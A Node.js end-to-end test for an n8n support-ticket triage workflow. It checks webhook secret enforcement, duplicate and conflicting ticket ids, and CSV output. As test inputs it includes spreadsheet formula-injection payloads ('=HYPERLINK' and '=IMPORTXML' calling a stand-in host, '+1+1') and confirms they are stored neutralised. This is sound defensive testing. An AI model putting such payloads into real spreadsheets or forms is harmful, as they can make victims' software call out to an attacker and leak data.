// End-to-end run in a real, local n8n 2.49.9 (no account, no API key, no internet calls from the workflow).
// 1) import the workflow and a throwaway Header Auth credential, 2) manual run over the 13 sample
// tickets, 3) error branch with a missing output folder, 4) review queue with a stand-in for the model
// node (only category names from the fixed list get through), 5) publish + start n8n and send tickets
// to the production webhook: secret header required, formula text stored as plain text, reused ticket
// id sent to review, webhook without a credential refuses every request.
// Run: node tests/n8n-e2e.mjs        (first run downloads n8n through npx, a few minutes)
// Override the n8n command with N8N_CMD, e.g. N8N_CMD="n8n" if it is installed globally.
import { execFileSync, spawn } from "node:child_process";
import { randomBytes } from "node:crypto";
import { mkdirSync, readFileSync, rmSync, writeFileSync, readdirSync, existsSync } from "node:fs";
import assert from "node:assert/strict";

const root = new URL("..", import.meta.url).pathname;
const run = `${root}.test-run`;
const out = `${run}/output`;
const PORT = Number(process.env.N8N_TEST_PORT ?? 5688);
const CMD = (process.env.N8N_CMD ?? "npx -y -p node@24 -p n8n@2.49.9 n8n").split(" ");
const env = {
  ...process.env,
  N8N_USER_FOLDER: `${run}/n8n`,
  N8N_RESTRICT_FILE_ACCESS_TO: out,
  N8N_DIAGNOSTICS_ENABLED: "false",
  N8N_PERSONALIZATION_ENABLED: "false",
  N8N_PORT: String(PORT),
  N8N_SECURE_COOKIE: "false",
  N8N_LISTEN_ADDRESS: "127.0.0.1",
  GENERIC_TIMEZONE: "UTC",
};
const log = [];
const step = (msg) => { log.push(msg); console.log(msg); };
const n8n = (args, opts = {}) => execFileSync(CMD[0], [...CMD.slice(1), ...args], { env, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"], timeout: 300000, ...opts });

// Small CSV reader (quoted fields, doubled quotes). Returns one object per row.
function parseCsv(text) {
  const rows = [];
  let row = [], field = "", quoted = false;
  const src = text.replace(/^\ufeff/, "");
  for (let i = 0; i < src.length; i++) {
    const ch = src[i];
    if (quoted) {
      if (ch === '"' && src[i + 1] === '"') { field += '"'; i++; }
      else if (ch === '"') quoted = false;
      else field += ch;
    } else if (ch === '"') quoted = true;
    else if (ch === ",") { row.push(field); field = ""; }
    else if (ch === "\n" || ch === "\r") {
      if (ch === "\r" && src[i + 1] === "\n") i++;
      row.push(field); rows.push(row); row = []; field = "";
    } else field += ch;
  }
  if (field !== "" || row.length) { row.push(field); rows.push(row); }
  const [cols, ...data] = rows;
  return data.map((r) => Object.fromEntries(cols.map((c, i) => [c, r[i] ?? ""])));
}
const readCsv = (path) => parseCsv(readFileSync(path, "utf8"));
const expected = readCsv(`${root}sample-data/expected-results.csv`);
const fileFor = (prefix, dir = out) => readdirSync(dir).find((f) => f.startsWith(prefix));

// Throwaway secret for this run only. It lives in the temporary n8n database, never in the workflow file.
const HEADER = "X-Webhook-Secret";
const SECRET = randomBytes(32).toString("hex");
const CREDENTIAL = { id: "b1DemoHeaderAuth1", name: "Support webhook secret (test run)" };

// Copies the shipped workflow with a new id and output folder. `edit` adapts the copy for one scenario.
function prepare(id, outputDir, edit = () => {}) {
  const wf = JSON.parse(readFileSync(`${root}workflow/support-ticket-triage.json`, "utf8"));
  wf.id = id;
  wf.nodes.find((n) => n.name === "Settings").parameters.assignments.assignments[0].value = outputDir;
  const hook = wf.nodes.find((n) => n.name === "Webhook: new ticket");
  hook.credentials = { httpHeaderAuth: CREDENTIAL }; // what picking the credential in the editor does
  edit(wf, hook);
  const path = `${run}/${id}.json`;
  writeFileSync(path, JSON.stringify(wf));
  return path;
}

rmSync(run, { recursive: true, force: true });
mkdirSync(out, { recursive: true });
mkdirSync(`${run}/n8n`, { recursive: true });
step(`n8n version: ${n8n(["--version"]).trim()}`);

// 1) import
writeFileSync(`${run}/credential.json`, JSON.stringify([{ ...CREDENTIAL, type: "httpHeaderAuth", data: { name: HEADER, value: SECRET } }]));
n8n(["import:credentials", `--input=${run}/credential.json`]);
rmSync(`${run}/credential.json`);
n8n(["import:workflow", `--input=${prepare("b1DemoTriage0001", out)}`]);
n8n(["import:workflow", `--input=${prepare("b1DemoTriage0002", `${out}/folder-that-does-not-exist`)}`]);
// Stand-in for the model step (no model, no key): returns a category for one ticket and hostile text for the other.
mkdirSync(`${out}/ai`, { recursive: true });
n8n(["import:workflow", `--input=${prepare("b1DemoTriage0003", `${out}/ai`, (wf, hook) => {
  hook.parameters.path = "support-ticket-ai";
  hook.webhookId = "0c1f6f0e-52c7-4b9b-a3f2-8f6f5e1f7a03";
  const ai = wf.nodes.find((n) => n.name === "Suggest category (AI)");
  Object.assign(ai, {
    type: "n8n-nodes-base.set", typeVersion: 3.4, disabled: false,
    parameters: { mode: "manual", assignments: { assignments: [{ id: "t1", name: "text", type: "string", value: "={{ $json.ticket_id === 'T-1006' ? ' Billing\\n' : '=HYPERLINK(\"http://198.51.100.7\",\"open\")' }}" }] }, options: {} },
  });
  delete wf.connections["Model (your API key)"];
})}`]);
// The file exactly as shipped: authentication on, no credential picked yet.
mkdirSync(`${out}/nocred`, { recursive: true });
n8n(["import:workflow", `--input=${prepare("b1DemoTriage0004", `${out}/nocred`, (wf, hook) => {
  hook.parameters.path = "support-ticket-nocred";
  hook.webhookId = "7a0e2b61-3d0c-4a55-9d3e-1b2c9f4d6e04";
  delete hook.credentials;
})}`]);
step("PASS import: workflow and a throwaway Header Auth credential imported into a fresh n8n database");

// 2) manual run over the sample tickets
n8n(["execute", "--id=b1DemoTriage0001", "--rawOutput"]);
const triaged = readCsv(`${out}/${fileFor("triaged-tickets_")}`);
const review = readCsv(`${out}/${fileFor("review-queue_")}`);
const rejected = readCsv(`${out}/${fileFor("rejected_")}`);
const logLines = readFileSync(`${out}/triage-log.jsonl`, "utf8").trim().split("\n").map((l) => JSON.parse(l));
const want = (s) => expected.filter((e) => s.includes(e.status)).map((e) => e.ticket_id);
assert.deepEqual(triaged.map((r) => r.ticket_id), want(["ok"]));
assert.deepEqual(review.map((r) => r.ticket_id), want(["unknown_category"]));
assert.deepEqual(rejected.map((r) => `${r.ticket_id}:${r.status}`).sort(), expected.filter((e) => ["invalid", "duplicate"].includes(e.status)).map((e) => `${e.ticket_id}:${e.status}`).sort());
assert.equal(triaged.length + review.length + rejected.length, expected.length, "row count reconciles: input = triaged + review + rejected");
assert.deepEqual(logLines.map((l) => [l.ticket_id, l.status, l.category, l.priority, l.problems]), expected.map((e) => [e.ticket_id, e.status, e.category, e.priority, e.problems]));
for (const r of triaged) {
  const e = expected.find((x) => x.ticket_id === r.ticket_id && x.status === "ok");
  assert.equal(`${r.category}/${r.priority}`, `${e.category}/${e.priority}`, r.ticket_id);
}
assert.ok(review.every((r) => r.reason === "unknown_category" && r.suggested_category === ""), "review rows carry the reason; no suggestion while the suggestion template is off");
step(`PASS manual run: ${expected.length} sample tickets -> ${triaged.length} triaged, ${review.length} review queue, ${rejected.length} rejected; ${logLines.length} log lines`);
// Keep the sample run's files as the reference output (before the webhook calls add more runs).
const reference = Object.fromEntries(readdirSync(out).filter((f) => f.endsWith(".csv")).map((f) => [f.replace(/_run-\d+/, ""), readFileSync(`${out}/${f}`)]));

// 3) error branch: output folder missing -> run stops with the readable message
let failed = "";
try {
  n8n(["execute", "--id=b1DemoTriage0002", "--rawOutput"]);
} catch (e) {
  failed = `${e.stdout}\n${e.stderr}`;
}
const blob = failed || "";
assert.match(blob, /Could not write an output file/, "error branch message");
step("PASS error branch: missing output folder stops the run with 'Could not write an output file ...'");

// The file as shipped (no credential picked yet) still runs the sample tickets from the editor.
n8n(["execute", "--id=b1DemoTriage0004", "--rawOutput"]);
const shippedLog = readFileSync(`${out}/nocred/triage-log.jsonl`, "utf8").trim().split("\n");
assert.equal(shippedLog.length, expected.length);
const shippedFiles = readdirSync(`${out}/nocred`).length;
step(`PASS file as shipped: manual sample run works before any credential is set (${shippedLog.length} log lines)`);

// 4) model output is checked against the fixed list before it reaches the review queue
n8n(["execute", "--id=b1DemoTriage0003", "--rawOutput"]);
const aiReview = readCsv(`${out}/ai/${fileFor("review-queue_", `${out}/ai`)}`);
assert.deepEqual(aiReview.map((r) => [r.ticket_id, r.suggested_category]), [["T-1006", "billing"], ["T-1012", "other"]]);
step("PASS model output check: a listed category is kept (\" Billing\\n\" -> billing), anything else becomes \"other\" (formula text never reaches the CSV)");

// 5) production webhook
n8n(["publish:workflow", "--id=b1DemoTriage0001"]);
let noCredPublish = "published";
try {
  n8n(["publish:workflow", "--id=b1DemoTriage0004"]);
} catch (e) {
  noCredPublish = `refused: ${`${e.stdout}\n${e.stderr}`.trim().split("\n").pop()}`;
}
const server = spawn(CMD[0], [...CMD.slice(1), "start"], { env, stdio: ["ignore", "pipe", "pipe"], detached: true });
let serverLog = "";
server.stdout.on("data", (d) => (serverLog += d));
server.stderr.on("data", (d) => (serverLog += d));
try {
  const base = `http://127.0.0.1:${PORT}`;
  // Ready when the production webhook is registered: a GET then answers "Did you mean to make a POST request?"
  let ready = false;
  for (let i = 0; i < 180 && !ready; i++) {
    if (server.exitCode !== null) throw new Error(`n8n start exited:\n${serverLog.slice(-2000)}`);
    try { ready = /POST request/.test(await (await fetch(`${base}/webhook/support-ticket`)).text()); } catch {}
    if (!ready) await new Promise((r) => setTimeout(r, 1000));
  }
  assert.ok(ready, "production webhook registered");
  const send = async (path, body, headers = {}) => {
    const r = await fetch(`${base}/webhook/${path}`, { method: "POST", headers: { "content-type": "application/json", ...headers }, body: JSON.stringify(body) });
    const text = await r.text();
    let json = {};
    try { json = JSON.parse(text); } catch {}
    return { code: r.status, body: json, text };
  };
  const post = (body) => send("support-ticket", body, { [HEADER]: SECRET });
  const t = { ticket_id: "T-3001", email: "web.sample@example.com", name: "Web Sample", subject: "Refund", message: "I need a refund for a double charge." };
  const logCount = () => readFileSync(`${out}/triage-log.jsonl`, "utf8").trim().split("\n").length;

  // The secret header is required: nothing runs without it.
  const before = logCount();
  for (const [label, headers] of [["no secret header", {}], ["wrong secret", { [HEADER]: "not-the-secret" }], ["secret in the wrong header", { "X-Api-Key": SECRET }]]) {
    const r = await send("support-ticket", { ...t, ticket_id: "T-3999" }, headers);
    assert.equal(r.code, 403, `${label}: HTTP ${r.code} ${r.text.slice(0, 200)}`);
    assert.ok(!r.text.includes(SECRET) && !/T-3999/.test(r.text), `${label}: the answer gives nothing away`);
    step(`PASS webhook ${label}: HTTP ${r.code}`);
  }
  await new Promise((r) => setTimeout(r, 2500));
  assert.equal(logCount(), before, "rejected requests start no run and write nothing");
  step("PASS webhook without the secret: no run started, nothing written");

  // The file as shipped (no credential picked) must not accept anything.
  const open = await send("support-ticket-nocred", t, {});
  const withSecret = await send("support-ticket-nocred", t, { [HEADER]: SECRET });
  assert.ok(open.code >= 400 && withSecret.code >= 400, `no credential: HTTP ${open.code} / ${withSecret.code}`);
  await new Promise((r) => setTimeout(r, 1500));
  assert.equal(readdirSync(`${out}/nocred`).length, shippedFiles, "no credential: the webhook processed nothing");
  assert.equal(readFileSync(`${out}/nocred/triage-log.jsonl`, "utf8").trim().split("\n").length, shippedLog.length, "no credential: no ticket was logged");
  step(`PASS webhook with no credential picked (publish ${noCredPublish.slice(0, 120)}): HTTP ${open.code}, nothing processed`);

  const formula = '=IMPORTXML("http://198.51.100.7/x","//a")';
  const cases = [
    ["valid ticket", t, 200, { status: "ok", category: "billing", priority: "normal" }],
    ["same ticket sent again", t, 200, { status: "duplicate" }],
    ["missing email", { ...t, ticket_id: "T-3002", email: "" }, 422, { status: "invalid", problems: "missing_email" }],
    ["unknown category", { ...t, ticket_id: "T-3003", subject: "Hello", message: "Do you sponsor local events?" }, 200, { status: "unknown_category" }],
    ["urgent outage", { ...t, ticket_id: "T-3004", subject: "Outage", message: "Login error for everyone, urgent" }, 200, { status: "ok", category: "technical", priority: "high" }],
    ["formula text in subject and name", { ...t, ticket_id: "T-3005", name: "+1+1", subject: formula }, 200, { status: "ok", category: "billing" }],
    ["same ticket id from another sender", { ...t, email: "other.sample@example.com" }, 200, { status: "id_conflict", problems: "ticket_id_reused" }],
    ["over-long subject", { ...t, ticket_id: "T-3006", subject: "s".repeat(201) }, 422, { status: "invalid", problems: "too_long_subject" }],
    ["wrong type", { ...t, ticket_id: 3007 }, 422, { status: "invalid", problems: "invalid_type_ticket_id" }],
  ];
  for (const [label, body, code, fields] of cases) {
    // The webhook answers before the run ends; static data (seen ids) is saved when the run ends.
    await new Promise((r) => setTimeout(r, 2500));
    const r = await post(body);
    assert.equal(r.code, code, `${label}: HTTP ${r.code} ${JSON.stringify(r.body)}`);
    for (const [k, v] of Object.entries(fields)) assert.equal(r.body[k], v, `${label}: ${k}`);
    step(`PASS webhook ${label}: HTTP ${r.code} ${JSON.stringify(r.body)}`);
  }
  await new Promise((r) => setTimeout(r, 1500));
  const lines = logCount();
  assert.equal(lines, expected.length + cases.length, "log appended once per webhook ticket");
  step(`PASS local log: triage-log.jsonl has ${lines} lines (${expected.length} manual + ${cases.length} webhook)`);

  // What reached the files: formula text starts with an apostrophe, the reused id sits in the review queue.
  const rowsOf = (prefix) => readdirSync(out).filter((f) => f.startsWith(prefix)).flatMap((f) => parseCsv(readFileSync(`${out}/${f}`, "utf8")));
  const stored = rowsOf("triaged-tickets_").find((r) => r.ticket_id === "T-3005");
  assert.equal(stored.subject, `'${formula}`);
  assert.equal(stored.name, "'+1+1");
  for (const prefix of ["triaged-tickets_", "review-queue_", "rejected_"]) {
    for (const row of rowsOf(prefix)) for (const [k, v] of Object.entries(row)) assert.doesNotMatch(v, /^[=+\-@\t\r]/, `${prefix} ${k}: ${v}`);
  }
  step("PASS formula text: stored with a leading apostrophe; no cell in any CSV starts with = + - @");
  const conflict = rowsOf("review-queue_").find((r) => r.ticket_id === "T-3001");
  assert.equal(conflict?.reason, "id_conflict");
  assert.equal(conflict?.email, "other.sample@example.com");
  step("PASS reused ticket id: kept for review (reason id_conflict), not dropped as a duplicate");
} finally {
  // npx starts n8n as a child process: stop the whole process group.
  try { process.kill(-server.pid, "SIGTERM"); } catch {}
  await new Promise((r) => setTimeout(r, 3000));
  try { process.kill(-server.pid, "SIGKILL"); } catch {}
}

mkdirSync(`${root}test-output`, { recursive: true });
writeFileSync(`${root}test-output/n8n-e2e.txt`, `# node tests/n8n-e2e.mjs  (${new Date().toISOString()})\n${log.join("\n")}\nALL PASS\n`);
for (const [name, data] of Object.entries(reference)) writeFileSync(`${root}test-output/${name}`, data);
writeFileSync(`${root}test-output/triage-log.jsonl`, readFileSync(`${out}/triage-log.jsonl`));
console.log("ALL PASS");
if (existsSync(run) && !process.env.KEEP_TEST_RUN) rmSync(run, { recursive: true, force: true });
